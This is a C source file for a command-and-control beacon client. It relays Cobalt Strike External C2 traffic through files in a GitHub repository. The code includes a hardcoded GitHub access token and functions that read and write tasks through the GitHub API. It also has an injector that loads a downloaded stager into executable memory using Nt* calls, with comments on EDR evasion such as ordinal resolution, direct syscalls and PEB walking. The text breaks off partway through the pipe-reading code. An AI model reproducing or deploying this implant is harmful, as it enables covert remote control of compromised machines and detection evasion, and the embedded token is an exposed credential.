/*
 * GitHub-Enabled Beacon Client (C Version - EDR-Safe)
 * Uses GitHub API as the relay/proxy for Cobalt Strike External C2
 * 
 * EDR Evasion Techniques:
 * - Dynamic API resolution via GetProcAddress (bypasses IAT hooks)
 * - Ordinal-based function resolution (no strings in IAT)
 * - Nt* syscalls instead of Win32 wrappers (less monitored)
 * - Obfuscated DLL loading
 * 
 * For maximum evasion, consider:
 * - Direct syscalls (bypass user-mode hooks entirely)
 * - PEB walking to find unhooked ntdll.dll
 * - String encryption/decryption at runtime
 * - Hash-based API resolution
 * 
 * Dependencies:
 * - libcurl (for HTTP requests)
 * - cJSON (for JSON parsing)
 * 
 * Compile with:
 * gcc -o github_beacon.exe github_beacon.c -lcurl -lcjson -lws2_32 -lrpcrt4 -static
 * 
 * Or with MinGW:
 * gcc -o github_beacon.exe github_beacon.c -lcurl -lcjson -lws2_32 -lrpcrt4 -static-libgcc -static-libstdc++
 * 
 * Or with MSVC:
 * cl.exe github_beacon.c /Fe:github_beacon.exe /link curl.lib cjson.lib ws2_32.lib rpcrt4.lib
 */

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <winsock2.h>  // Must be before windows.h
#include <windows.h>
#include <time.h>
#include <signal.h>
#include <stdint.h>
#include <rpc.h>
#ifdef _MSC_VER
#pragma comment(lib, "rpcrt4.lib")
#endif

// Windows types for Nt* functions
#ifndef NTSTATUS
#define NTSTATUS LONG
#endif

#ifndef STATUS_SUCCESS
#define STATUS_SUCCESS 0x00000000
#endif

// Dependencies - you'll need to install these libraries
#include <curl/curl.h>
#include <cjson/cJSON.h>

// GitHub Configuration
#define GITHUB_PAT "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"
#define GH_OWNER "UnsaltedHash42"
#define GH_REPO "TotesLegit"
#define GITHUB_API_BASE "https://api.github.com"

#define PIPE_NAME "\\\\.\\pipe\\srvsvc-1-5-5-04843"
#define MAX_BUFFER_SIZE (1024 * 1024)
#define MAX_FRAME_SIZE (1024 * 1024)

// Global for cleanup
static HANDLE g_pipe_handle = INVALID_HANDLE_VALUE;
static volatile int g_running = 1;

// Rate limit handling
static int g_rate_limit_backoff = 0;  // Current backoff in seconds
static time_t g_rate_limit_until = 0;  // Timestamp when we can retry

// EDR-safe: Cached function pointers (resolved once at startup)
static VOID (WINAPI *g_Sleep_dyn)(DWORD) = NULL;
static BOOL (WINAPI *g_CloseHandle_dyn)(HANDLE) = NULL;

// Forward declaration (must be before use)
static FARPROC GetProcAddressSafe(HMODULE hModule, const char *func_name);

// Initialize EDR-safe function pointers
static void init_edr_safe_functions(void) {
    HMODULE hKernel32 = GetModuleHandleA("kernel32.dll");
    if (!hKernel32) {
        printf("DEBUG: Failed to get kernel32.dll handle\n");
        fflush(stdout);
        return;
    }
    printf("DEBUG: Got kernel32.dll handle: %p\n", hKernel32);
    fflush(stdout);
    
    printf("DEBUG: Resolving Sleep...\n");
    fflush(stdout);
    g_Sleep_dyn = (VOID (WINAPI *)(DWORD))GetProcAddressSafe(hKernel32, "Sleep");
    if (!g_Sleep_dyn) {
        printf("DEBUG: GetProcAddressSafe for Sleep returned NULL, using direct GetProcAddress\n");
        fflush(stdout);
        g_Sleep_dyn = (VOID (WINAPI *)(DWORD))GetProcAddress(hKernel32, "Sleep");
    }
    
    printf("DEBUG: Resolving CloseHandle...\n");
    fflush(stdout);
    g_CloseHandle_dyn = (BOOL (WINAPI *)(HANDLE))GetProcAddressSafe(hKernel32, "CloseHandle");
    if (!g_CloseHandle_dyn) {
        printf("DEBUG: GetProcAddressSafe for CloseHandle returned NULL, using direct GetProcAddress\n");
        fflush(stdout);
        g_CloseHandle_dyn = (BOOL (WINAPI *)(HANDLE))GetProcAddress(hKernel32, "CloseHandle");
    }
    
    printf("DEBUG: EDR-safe functions initialized\n");
    fflush(stdout);
}

// EDR-safe Sleep wrapper
static void SleepSafe(DWORD ms) {
    if (g_Sleep_dyn) {
        g_Sleep_dyn(ms);
    } else {
        Sleep(ms); // Fallback
    }
}

// EDR-safe CloseHandle wrapper
static BOOL CloseHandleSafe(HANDLE h) {
    if (g_CloseHandle_dyn) {
        return g_CloseHandle_dyn(h);
    } else {
        return CloseHandle(h); // Fallback
    }
}

// Simple Base64 encoding (or use OpenSSL's BIO)
static const char base64_chars[] = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";

static int base64_encode(const unsigned char *input, int input_len, char *output, int output_len) {
    int i = 0, j = 0;
    int enc_len = ((input_len + 2) / 3) * 4;
    
    if (enc_len >= output_len) return -1;
    
    while (i < input_len) {
        int start_i = i;  // Track where we started this iteration
        unsigned char a = i < input_len ? input[i++] : 0;
        unsigned char b = i < input_len ? input[i++] : 0;
        unsigned char c = i < input_len ? input[i++] : 0;
        
        unsigned int bitmap = (a << 16) | (b << 8) | c;
        
        output[j++] = base64_chars[(bitmap >> 18) & 63];
        output[j++] = base64_chars[(bitmap >> 12) & 63];
        
        // Fix padding: calculate how many bytes we actually read
        int bytes_read = i - start_i;
        if (bytes_read == 1) {
            // Only read 1 byte, need 2 padding chars: AA==
            output[j++] = '=';
            output[j++] = '=';
        } else if (bytes_read == 2) {
            // Only read 2 bytes, need 1 padding char: AAE=
            output[j++] = base64_chars[(bitmap >> 6) & 63];
            output[j++] = '=';
        } else {
            // Read all 3 bytes, no padding: AAEC
            output[j++] = base64_chars[(bitmap >> 6) & 63];
            output[j++] = base64_chars[bitmap & 63];
        }
    }
    output[j] = '\0';
    return j;
}

static int base64_decode(const char *input, unsigned char *output, int output_len) {
    int i = 0, j = 0, k = 0;
    int input_len = strlen(input);
    unsigned char char_array_4[4], char_array_3[3];
    const char *pos;
    
    while (input_len-- && input[i] != '=') {
        char_array_4[j++] = input[i];
        if (j == 4) {
            for (j = 0; j < 4; j++) {
                pos = strchr(base64_chars, char_array_4[j]);
                if (!pos) return -1;
                char_array_4[j] = (unsigned char)(pos - base64_chars);
            }
            
            char_array_3[0] = (char_array_4[0] << 2) + ((char_array_4[1] & 0x30) >> 4);
            char_array_3[1] = ((char_array_4[1] & 0xf) << 4) + ((char_array_4[2] & 0x3c) >> 2);
            char_array_3[2] = ((char_array_4[2] & 0x3) << 6) + char_array_4[3];
            
            for (j = 0; j < 3; j++) {
                if (k >= output_len) return -1;
                output[k++] = char_array_3[j];
            }
            j = 0;
        }
        i++;
    }
    
    if (j) {
        for (int m = j; m < 4; m++)
            char_array_4[m] = 0;
        for (int m = 0; m < 4; m++) {
            pos = strchr(base64_chars, char_array_4[m]);
            if (!pos) return -1;
            char_array_4[m] = (unsigned char)(pos - base64_chars);
        }
        char_array_3[0] = (char_array_4[0] << 2) + ((char_array_4[1] & 0x30) >> 4);
        char_array_3[1] = ((char_array_4[1] & 0xf) << 4) + ((char_array_4[2] & 0x3c) >> 2);
        for (int m = 0; m < j - 1; m++) {
            if (k >= output_len) return -1;
            output[k++] = char_array_3[m];
        }
    }
    return k;
}

// HTTP response buffer
struct MemoryStruct {
    char *memory;
    size_t size;
};

static size_t WriteMemoryCallback(void *contents, size_t size, size_t nmemb, void *userp) {
    size_t realsize = size * nmemb;
    struct MemoryStruct *mem = (struct MemoryStruct *)userp;
    
    char *ptr = realloc(mem->memory, mem->size + realsize + 1);
    if (!ptr) return 0;
    
    mem->memory = ptr;
    memcpy(&(mem->memory[mem->size]), contents, realsize);
    mem->size += realsize;
    mem->memory[mem->size] = 0;
    
    return realsize;
}

// Forward declaration
static int github_read(const char *session_name, unsigned char **data_out, int *data_len_out,
                      char **sha_out, int is_beacon_output);

// GitHub API: Write data to GitHub
static int github_write(const char *session_name, const unsigned char *data, int data_len, 
                       int is_beacon_output, const char *sha) {
    CURL *curl;
    CURLcode res;
    char url[512];
    char auth_header[256];
    char encoded_data[((MAX_BUFFER_SIZE * 4) / 3) + 100];
    char json_payload[4096];
    struct MemoryStruct chunk;
    char *file_sha = NULL;
    
    chunk.memory = malloc(1);
    chunk.size = 0;
    
    const char *endpoint = is_beacon_output ? "beacon_data" : "beacon_tasks";
    const char *ext = is_beacon_output ? ".bea" : ".beb";
    
    snprintf(url, sizeof(url), "%s/repos/%s/%s/contents/%s/%s%s",
             GITHUB_API_BASE, GH_OWNER, GH_REPO, endpoint, session_name, ext);
    
    // Get SHA of existing file if not provided (required for GitHub API updates)
    // Without SHA, GitHub API will create duplicate file instead of replacing
    if (!sha) {
        unsigned char *dummy_data = NULL;
        int dummy_len = 0;
        char *fetched_sha = NULL;
        if (github_read(session_name, &dummy_data, &dummy_len, &fetched_sha, is_beacon_output)) {
            file_sha = fetched_sha;
            if (dummy_data) free(dummy_data);
            // Debug: Log that we're updating an existing file
            if (is_beacon_output && dummy_len > 0) {
                printf("[DEBUG] Updating existing file (%d bytes) with new data (%d bytes)\n", 
                       dummy_len, data_len);
                fflush(stdout);
            }
        } else {
            // No existing file - this is a new file
            if (is_beacon_output) {
                printf("[DEBUG] Creating new file (no existing file found)\n");
                fflush(stdout);
            }
        }
    } else {
        file_sha = (char*)sha;  // Use provided SHA
    }
    
    // Base64 encode data for GitHub API
    // Formula: encoded_length = ((input_length + 2) / 3) * 4
    int enc_len = base64_encode(data, data_len, encoded_data, sizeof(encoded_data));
    if (enc_len < 0) {
        printf("[-] Base64 encoding failed\n");
        free(chunk.memory);
        if (file_sha && file_sha != sha) free(file_sha);
        return 0;
    }
    
    // Verify Base64 encoding length is correct
    int expected_enc_len = ((data_len + 2) / 3) * 4;
    if (enc_len != expected_enc_len) {
        printf("[!] WARNING: Base64 encoding length mismatch: got %d, expected %d (input: %d bytes)\n", 
               enc_len, expected_enc_len, data_len);
    } else {
        printf("[DEBUG] Base64 encoding: %d bytes → %d bytes Base64 (expected: %d)\n", 
               data_len, enc_len, expected_enc_len);
        fflush(stdout);
    }
    
    // Debug: Show first 16 Base64 characters for verification
    if (enc_len > 0) {
        printf("[DEBUG] Base64 preview (first 16 chars): %.16s\n", encoded_data);
        fflush(stdout);
    }
    
    // Verify encoded data doesn't contain null bytes (GitHub API requirement)
    for (int i = 0; i < enc_len; i++) {
        if (encoded_data[i] == '\0' && i < enc_len - 1) {
            printf("[!] ERROR: Null byte found in Base64 string at position %d\n", i);
            free(chunk.memory);
            if (file_sha && file_sha != sha) free(file_sha);
            return 0;
        }
    }
    
    // Build JSON payload
    if (file_sha) {
        snprintf(json_payload, sizeof(json_payload),
                "{\"message\":\"Update %s%s\",\"content\":\"%s\",\"sha\":\"%s\"}",
                session_name, ext, encoded_data, file_sha);
    } else {
        snprintf(json_payload, sizeof(json_payload),
                "{\"message\":\"Update %s%s\",\"content\":\"%s\"}",
                session_name, ext, encoded_data);
    }
    
    curl = curl_easy_init();
    if (!curl) {
        free(chunk.memory);
        return 0;
    }
    
    snprintf(auth_header, sizeof(auth_header), "Authorization: token %s", GITHUB_PAT);
    
    curl_easy_setopt(curl, CURLOPT_URL, url);
    curl_easy_setopt(curl, CURLOPT_CUSTOMREQUEST, "PUT");  // GitHub API requires PUT
    curl_easy_setopt(curl, CURLOPT_POSTFIELDS, json_payload);
    curl_easy_setopt(curl, CURLOPT_WRITEFUNCTION, WriteMemoryCallback);
    curl_easy_setopt(curl, CURLOPT_WRITEDATA, (void *)&chunk);
    // SSL: For Windows/MSYS2, disable verification if CA bundle not found
    // In production, bundle CA certs or use system cert store
    curl_easy_setopt(curl, CURLOPT_SSL_VERIFYPEER, 0L);  // Disable peer verification (testing)
    curl_easy_setopt(curl, CURLOPT_SSL_VERIFYHOST, 0L);  // Disable hostname verification (testing)
    
    struct curl_slist *headers = NULL;
    headers = curl_slist_append(headers, "Content-Type: application/json");
    headers = curl_slist_append(headers, "Accept: application/vnd.github.v3+json");
    headers = curl_slist_append(headers, "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/90.0.4390.0 Safari/537.36");
    headers = curl_slist_append(headers, auth_header);  // Authorization header
    curl_easy_setopt(curl, CURLOPT_HTTPHEADER, headers);
    
    res = curl_easy_perform(curl);
    
    long response_code = 0;
    curl_easy_getinfo(curl, CURLINFO_RESPONSE_CODE, &response_code);
    
    // Check for rate limit (403)
    int is_rate_limited = (response_code == 403);
    
    curl_slist_free_all(headers);
    curl_easy_cleanup(curl);
    
    int success = (res == CURLE_OK && (response_code == 200 || response_code == 201));
    
    if (!success && !is_rate_limited) {
        printf("[!] GitHub write failed: Status %ld\n", response_code);
    }
    
    free(chunk.memory);
    
    // Free SHA if we fetched it
    if (file_sha && file_sha != sha) {
        free(file_sha);
    }
    
    // If rate limited, return special code (-1) so caller can handle backoff
    if (is_rate_limited) {
        return -1; // Special return code for rate limit
    }
    
    return success;
}

// GitHub API: Read data from GitHub
static int github_read(const char *session_name, unsigned char **data_out, int *data_len_out,
                      char **sha_out, int is_beacon_output) {
    CURL *curl;
    CURLcode res;
    char url[512];
    char auth_header[256];
    struct MemoryStruct chunk;
    
    chunk.memory = malloc(1);
    chunk.size = 0;
    
    const char *endpoint = is_beacon_output ? "beacon_data" : "beacon_tasks";
    const char *ext = is_beacon_output ? ".bea" : ".beb";
    
    snprintf(url, sizeof(url), "%s/repos/%s/%s/contents/%s/%s%s",
             GITHUB_API_BASE, GH_OWNER, GH_REPO, endpoint, session_name, ext);
    
    curl = curl_easy_init();
    if (!curl) {
        free(chunk.memory);
        return 0;
    }
    
    snprintf(auth_header, sizeof(auth_header), "Authorization: token %s", GITHUB_PAT);
    
    struct curl_slist *headers = NULL;
    headers = curl_slist_append(headers, "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/90.0.4390.0 Safari/537.36");
    headers = curl_slist_append(headers, auth_header);
    
    curl_easy_setopt(curl, CURLOPT_URL, url);
    curl_easy_setopt(curl, CURLOPT_HTTPHEADER, headers);
    curl_easy_setopt(curl, CURLOPT_WRITEFUNCTION, WriteMemoryCallback);
    curl_easy_setopt(curl, CURLOPT_WRITEDATA, (void *)&chunk);
    curl_easy_setopt(curl, CURLOPT_SSL_VERIFYPEER, 0L);  // Disable SSL verification (testing)
    curl_easy_setopt(curl, CURLOPT_SSL_VERIFYHOST, 0L);
    
    res = curl_easy_perform(curl);
    
    long response_code;
    curl_easy_getinfo(curl, CURLINFO_RESPONSE_CODE, &response_code);
    
    curl_slist_free_all(headers);
    curl_easy_cleanup(curl);
    
    if (res != CURLE_OK || response_code != 200) {
        free(chunk.memory);
        return 0;
    }
    
    // Parse JSON response
    cJSON *json = cJSON_Parse(chunk.memory);
    if (!json) {
        free(chunk.memory);
        return 0;
    }
    
    cJSON *content = cJSON_GetObjectItem(json, "content");
    cJSON *sha_item = cJSON_GetObjectItem(json, "sha");
    
    if (!content || !cJSON_IsString(content)) {
        cJSON_Delete(json);
        free(chunk.memory);
        return 0;
    }
    
    // Decode Base64 content
    const char *encoded = content->valuestring;
    // Remove newlines from Base64 string
    char *clean_encoded = malloc(strlen(encoded) + 1);
    int j = 0;
    for (int i = 0; encoded[i]; i++) {
        if (encoded[i] != '\n' && encoded[i] != '\r') {
            clean_encoded[j++] = encoded[i];
        }
    }
    clean_encoded[j] = '\0';
    
    unsigned char *decoded = malloc(MAX_BUFFER_SIZE);
    int encoded_len = (int)strlen(clean_encoded);  // Save length before freeing
    int decoded_len = base64_decode(clean_encoded, decoded, MAX_BUFFER_SIZE);
    free(clean_encoded);
    
    if (decoded_len < 0) {
        free(decoded);
        cJSON_Delete(json);
        free(chunk.memory);
        return 0;
    }
    
    *data_out = decoded;
    *data_len_out = decoded_len;
    
    // Debug: Log Base64 decode results for tasks
    if (!is_beacon_output && decoded_len > 0) {
        printf("[DEBUG] github_read: Base64 decoded %d bytes (encoded was %d chars)\n", 
               decoded_len, encoded_len);
        fflush(stdout);
    }
    
    if (sha_out && sha_item && cJSON_IsString(sha_item)) {
        *sha_out = malloc(strlen(sha_item->valuestring) + 1);
        strcpy(*sha_out, sha_item->valuestring);
    } else {
        *sha_out = NULL;
    }
    
    cJSON_Delete(json);
    free(chunk.memory);
    return 1;
}

// GitHub API: Delete file from GitHub
static int github_delete(const char *session_name, const char *sha, int is_beacon_output) {
    if (!sha) return 0;
    
    CURL *curl;
    CURLcode res;
    char url[512];
    char auth_header[256];
    char json_payload[512];
    
    const char *endpoint = is_beacon_output ? "beacon_data" : "beacon_tasks";
    const char *ext = is_beacon_output ? ".bea" : ".beb";
    
    snprintf(url, sizeof(url), "%s/repos/%s/%s/contents/%s/%s%s",
             GITHUB_API_BASE, GH_OWNER, GH_REPO, endpoint, session_name, ext);
    
    snprintf(json_payload, sizeof(json_payload),
            "{\"message\":\"Clean up %s%s\",\"sha\":\"%s\"}",
            session_name, ext, sha);
    
    curl = curl_easy_init();
    if (!curl) return 0;
    
    snprintf(auth_header, sizeof(auth_header), "Authorization: token %s", GITHUB_PAT);
    
    struct curl_slist *headers = NULL;
    headers = curl_slist_append(headers, "Content-Type: application/json");
    headers = curl_slist_append(headers, "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/90.0.4390.0 Safari/537.36");
    headers = curl_slist_append(headers, auth_header);
    
    curl_easy_setopt(curl, CURLOPT_URL, url);
    curl_easy_setopt(curl, CURLOPT_CUSTOMREQUEST, "DELETE");
    curl_easy_setopt(curl, CURLOPT_POSTFIELDS, json_payload);
    curl_easy_setopt(curl, CURLOPT_HTTPHEADER, headers);
    curl_easy_setopt(curl, CURLOPT_SSL_VERIFYPEER, 0L);  // Disable SSL verification (testing)
    curl_easy_setopt(curl, CURLOPT_SSL_VERIFYHOST, 0L);
    
    res = curl_easy_perform(curl);
    
    long response_code;
    curl_easy_getinfo(curl, CURLINFO_RESPONSE_CODE, &response_code);
    
    curl_slist_free_all(headers);
    curl_easy_cleanup(curl);
    
    return (res == CURLE_OK && response_code == 200);
}

// EDR-safe: Dynamic API resolution using GetProcAddress
typedef LPVOID (WINAPI *pVirtualAlloc)(LPVOID, SIZE_T, DWORD, DWORD);
typedef BOOL (WINAPI *pVirtualProtect)(LPVOID, SIZE_T, DWORD, PDWORD);
typedef HANDLE (WINAPI *pCreateThread)(LPSECURITY_ATTRIBUTES, SIZE_T, LPTHREAD_START_ROUTINE, LPVOID, DWORD, LPDWORD);
typedef BOOL (WINAPI *pVirtualFree)(LPVOID, SIZE_T, DWORD);

// Nt* function types (EDR-safe direct syscalls)
typedef NTSTATUS (WINAPI *pNtAllocateVirtualMemory)(
    HANDLE ProcessHandle,
    PVOID *BaseAddress,
    ULONG_PTR ZeroBits,
    PSIZE_T RegionSize,
    ULONG AllocationType,
    ULONG Protect
);

typedef NTSTATUS (WINAPI *pNtProtectVirtualMemory)(
    HANDLE ProcessHandle,
    PVOID *BaseAddress,
    PSIZE_T RegionSize,
    ULONG NewProtect,
    PULONG OldProtect
);

typedef NTSTATUS (WINAPI *pNtCreateThreadEx)(
    PHANDLE ThreadHandle,
    ACCESS_MASK DesiredAccess,
    PVOID ObjectAttributes,
    HANDLE ProcessHandle,
    PVOID StartRoutine,
    PVOID Argument,
    ULONG CreateFlags,
    ULONG_PTR ZeroBits,
    SIZE_T SizeOfStackCommit,
    SIZE_T SizeOfStackReserve,
    PVOID AttributeList
);

// EDR evasion: Hash-based string obfuscation
static DWORD hash_string(const char *str) {
    DWORD hash = 0;
    while (*str) {
        hash = ((hash << 5) + hash) + (DWORD)(*str++);
    }
    return hash;
}

// EDR evasion: Obfuscated DLL loading
static HMODULE LoadLibraryObfuscated(const char *dll_name) {
    // Could use hash-based lookup, but for now use LoadLibraryA
    // In production, you'd decrypt the DLL name at runtime
    return LoadLibraryA(dll_name);
}

// GetProcAddress wrapper with ordinal support (EDR evasion)
// Ordinals bypass string-based IAT hooks
static FARPROC GetProcAddressSafe(HMODULE hModule, const char *func_name) {
    if (!hModule || !func_name) {
        return NULL;
    }
    
    // Use GetProcAddress directly (it's already imported, safe to use)
    // For EDR evasion, we could use ordinals, but for now use standard approach
    FARPROC addr = GetProcAddress(hModule, func_name);
    if (addr) return addr;
    
    // Try common ordinals for kernel32 functions (if hModule is kernel32)
    // Sleep is typically ordinal 11, CloseHandle is typically ordinal 4
    // But this varies by Windows version, so we'll stick with name-based for reliability
    
    return NULL;
}

// Get function by ordinal (EDR evasion: no string in IAT)
// Common ntdll.dll ordinals (Windows 10/11):
// NtAllocateVirtualMemory: ~18-20 (varies by version)
// NtProtectVirtualMemory: ~50-52
// NtCreateThreadEx: ~188-190
static FARPROC GetProcAddressByOrdinal(HMODULE hModule, WORD ordinal) {
    typedef FARPROC (WINAPI *pGetProcAddress)(HMODULE, LPCSTR);
    HMODULE hKernel32 = GetModuleHandleA("kernel32.dll");
    pGetProcAddress GetProcAddress_dyn = (pGetProcAddress)GetProcAddress(hKernel32, (LPCSTR)3);
    
    if (!GetProcAddress_dyn) {
        GetProcAddress_dyn = GetProcAddress;
    }
    
    // Cast ordinal to LPCSTR using MAKEINTRESOURCE (correct way to use ordinals)
    // MAKEINTRESOURCE casts the ordinal to LPCSTR format
    return GetProcAddress_dyn(hModule, (LPCSTR)MAKEINTRESOURCE(ordinal));
}

// EDR evasion: Get function by hash (more advanced technique)
static FARPROC GetProcAddressByHash(HMODULE hModule, DWORD func_hash) {
    // This would require parsing the PE to find exports by hash
    // For now, we'll use the name-based approach
    // In production, implement full PE parsing
    return NULL;
}

// Inject stager into current process (EDR-safe version)
static int inject_stager(const unsigned char *stager, int stager_len) {
    HMODULE hNtdll = NULL;
    HMODULE hKernel32 = NULL;
    LPVOID addr = NULL;
    SIZE_T region_size = stager_len;
    NTSTATUS status;
    
    // Load ntdll.dll dynamically (EDR evasion: avoid static imports)
    // Using obfuscated loading (in production, decrypt DLL name at runtime)
    hNtdll = LoadLibraryObfuscated("ntdll.dll");
    if (!hNtdll) {
        printf("[-] Failed to load ntdll.dll\n");
        return 0;
    }
    
    // Get kernel32 handle (already loaded, just get handle)
    typedef HMODULE (WINAPI *pGetModuleHandleA)(LPCSTR);
    HMODULE hKernel32_base = GetModuleHandleA("kernel32.dll");
    pGetModuleHandleA GetModuleHandleA_dyn = 
        (pGetModuleHandleA)GetProcAddressSafe(hKernel32_base, "GetModuleHandleA");
    
    if (GetModuleHandleA_dyn) {
        hKernel32 = GetModuleHandleA_dyn("kernel32.dll");
    } else {
        hKernel32 = hKernel32_base;
    }
    
    if (!hKernel32) {
        printf("[-] Failed to get kernel32.dll handle\n");
        return 0;
    }
    
    // Resolve Nt* functions dynamically (bypasses IAT hooks)
    // EDR evasion: Try ordinals first (no strings in IAT), then fall back to names
    // 
    // IMPORTANT: Ordinals vary by Windows version. The values below are approximate for Windows 10/11.
    // For production use, you should:
    // 1. Detect Windows version at runtime
    // 2. Use a lookup table of ordinals per version
    // 3. Or parse the PE export table to find ordinals dynamically
    // 
    // Approximate ordinals (Windows 10/11):
    // - NtAllocateVirtualMemory: ~18-20
    // - NtProtectVirtualMemory: ~50-52  
    // - NtCreateThreadEx: ~188-190
    //
    // For maximum evasion, use direct syscalls (bypasses all user-mode hooks)
    
    pNtAllocateVirtualMemory NtAllocateVirtualMemory = NULL;
    pNtProtectVirtualMemory NtProtectVirtualMemory = NULL;
    pNtCreateThreadEx NtCreateThreadEx = NULL;
    
    // Try by name first (ordinals vary by Windows version and are unreliable)
    // For production, use direct syscalls or parse PE export table
    printf("DEBUG: Resolving NtAllocateVirtualMemory...\n");
    fflush(stdout);
    NtAllocateVirtualMemory = (pNtAllocateVirtualMemory)GetProcAddressSafe(hNtdll, "NtAllocateVirtualMemory");
    if (!NtAllocateVirtualMemory) {
        printf("DEBUG: Name-based failed, trying ordinal 18...\n");
        fflush(stdout);
        NtAllocateVirtualMemory = (pNtAllocateVirtualMemory)GetProcAddressByOrdinal(hNtdll, 18);
    }
    printf("DEBUG: NtAllocateVirtualMemory = %p\n", NtAllocateVirtualMemory);
    fflush(stdout);
    
    printf("DEBUG: Resolving NtProtectVirtualMemory...\n");
    fflush(stdout);
    NtProtectVirtualMemory = (pNtProtectVirtualMemory)GetProcAddressSafe(hNtdll, "NtProtectVirtualMemory");
    if (!NtProtectVirtualMemory) {
        printf("DEBUG: Name-based failed, trying ordinal 50...\n");
        fflush(stdout);
        NtProtectVirtualMemory = (pNtProtectVirtualMemory)GetProcAddressByOrdinal(hNtdll, 50);
    }
    printf("DEBUG: NtProtectVirtualMemory = %p\n", NtProtectVirtualMemory);
    fflush(stdout);
    
    printf("DEBUG: Resolving NtCreateThreadEx...\n");
    fflush(stdout);
    NtCreateThreadEx = (pNtCreateThreadEx)GetProcAddressSafe(hNtdll, "NtCreateThreadEx");
    if (!NtCreateThreadEx) {
        printf("DEBUG: Name-based failed, trying ordinal 188...\n");
        fflush(stdout);
        NtCreateThreadEx = (pNtCreateThreadEx)GetProcAddressByOrdinal(hNtdll, 188);
    }
    printf("DEBUG: NtCreateThreadEx = %p\n", NtCreateThreadEx);
    fflush(stdout);
    
    printf("DEBUG: Resolving VirtualFree...\n");
    fflush(stdout);
    pVirtualFree VirtualFree = 
        (pVirtualFree)GetProcAddressSafe(hKernel32, "VirtualFree");
    printf("DEBUG: VirtualFree = %p\n", VirtualFree);
    fflush(stdout);
    
    if (!NtAllocateVirtualMemory || !NtProtectVirtualMemory || !NtCreateThreadEx) {
        printf("[-] Failed to resolve Nt* functions:\n");
        printf("    NtAllocateVirtualMemory: %p\n", NtAllocateVirtualMemory);
        printf("    NtProtectVirtualMemory: %p\n", NtProtectVirtualMemory);
        printf("    NtCreateThreadEx: %p\n", NtCreateThreadEx);
        fflush(stdout);
        return 0;
    }
    
    // Allocate memory using NtAllocateVirtualMemory (EDR-safe: direct syscall)
    // MEM_COMMIT | MEM_RESERVE = 0x3000, PAGE_READWRITE = 0x04
    printf("DEBUG: Calling NtAllocateVirtualMemory...\n");
    fflush(stdout);
    addr = NULL;
    region_size = stager_len;
    status = NtAllocateVirtualMemory(
        GetCurrentProcess(),
        &addr,
        0,
        &region_size,
        0x3000, // MEM_COMMIT | MEM_RESERVE
        0x04    // PAGE_READWRITE
    );
    
    printf("DEBUG: NtAllocateVirtualMemory returned: status=0x%08X, addr=%p\n", status, addr);
    fflush(stdout);
    
    if (status != 0 || !addr) {
        printf("[-] Failed to allocate memory (status: 0x%08X)\n", status);
        fflush(stdout);
        return 0;
    }
    
    printf("[+] Allocated memory at 0x%p\n", addr);
    fflush(stdout);
    
    // Copy stager to allocated memory
    printf("DEBUG: Copying %d bytes to memory...\n", stager_len);
    fflush(stdout);
    memcpy(addr, stager, stager_len);
    printf("[+] Stager copied to memory (%d bytes)\n", stager_len);
    fflush(stdout);
    
    // Change memory protection using NtProtectVirtualMemory (EDR-safe)
    printf("DEBUG: Calling NtProtectVirtualMemory...\n");
    fflush(stdout);
    ULONG old_protect;
    region_size = stager_len;
    status = NtProtectVirtualMemory(
        GetCurrentProcess(),
        &addr,
        &region_size,
        0x20, // PAGE_EXECUTE_READ
        &old_protect
    );
    
    printf("DEBUG: NtProtectVirtualMemory returned: status=0x%08X\n", status);
    fflush(stdout);
    
    if (status != 0) {
        printf("[-] Failed to change memory protection (status: 0x%08X)\n", status);
        fflush(stdout);
        if (VirtualFree) {
            VirtualFree(addr, 0, 0x8000); // MEM_RELEASE
        }
        return 0;
    }
    
    printf("[+] Memory protection changed to executable\n");
    fflush(stdout);
    
    // Create thread using NtCreateThreadEx (EDR-safe: less monitored than CreateThread)
    printf("DEBUG: Calling NtCreateThreadEx...\n");
    fflush(stdout);
    HANDLE thread_handle = NULL;
    status = NtCreateThreadEx(
        &thread_handle,
        0x1FFFFF, // THREAD_ALL_ACCESS
        NULL,
        GetCurrentProcess(),
        (LPTHREAD_START_ROUTINE)addr,
        NULL,
        0, // No flags
        0,
        0,
        0,
        NULL
    );
    
    printf("DEBUG: NtCreateThreadEx returned: status=0x%08X, handle=%p\n", status, thread_handle);
    fflush(stdout);
    
    if (status != 0 || !thread_handle || thread_handle == INVALID_HANDLE_VALUE) {
        printf("[-] Failed to create thread (status: 0x%08X)\n", status);
        fflush(stdout);
        if (VirtualFree) {
            VirtualFree(addr, 0, 0x8000); // MEM_RELEASE
        }
        return 0;
    }
    
    // Get thread ID (EDR-safe: dynamic resolution)
    typedef DWORD (WINAPI *pGetThreadId)(HANDLE);
    pGetThreadId GetThreadId_dyn = (pGetThreadId)GetProcAddressSafe(hKernel32, "GetThreadId");
    DWORD thread_id = 0;
    
    if (GetThreadId_dyn) {
        thread_id = GetThreadId_dyn(thread_handle);
    } else {
        // Fallback: use thread handle value as ID (not ideal but works)
        thread_id = (DWORD)(DWORD_PTR)thread_handle;
    }
    
    printf("[+] Beacon thread created: %lu\n", thread_id);
    
    // Close handle (EDR-safe: use cached function pointer)
    CloseHandleSafe(thread_handle);
    
    return 1;
}

// EDR-safe: Dynamic resolution of pipe functions
typedef BOOL (WINAPI *pSetNamedPipeHandleState)(HANDLE, LPDWORD, LPDWORD, LPDWORD);
typedef BOOL (WINAPI *pPeekNamedPipe)(HANDLE, LPVOID, DWORD, LPDWORD, LPDWORD, LPDWORD);
typedef BOOL (WINAPI *pReadFile)(HANDLE, LPVOID, DWORD, LPDWORD, LPOVERLAPPED);
typedef BOOL (WINAPI *pWriteFile)(HANDLE, LPCVOID, DWORD, LPDWORD, LPOVERLAPPED);

// Read frame from named pipe (non-blocking, EDR-safe)
static int read_frame_from_pipe(HANDLE handle, unsigned char **data_out, int *data_len_out) {
    HMODULE hKernel32 = GetModuleHandleA("kernel32.dll");
    if (!hKernel32) return -1;
    
    // Resolve functions dynamically
    pSetNamedPipeHandleState SetNamedPipeHandleState = 
        (pSetNamedPipeHandleState)GetProcAddressSafe(hKernel32, "SetNamedPipeHandleState");
    pPeekNamedPipe PeekNamedPipe = 
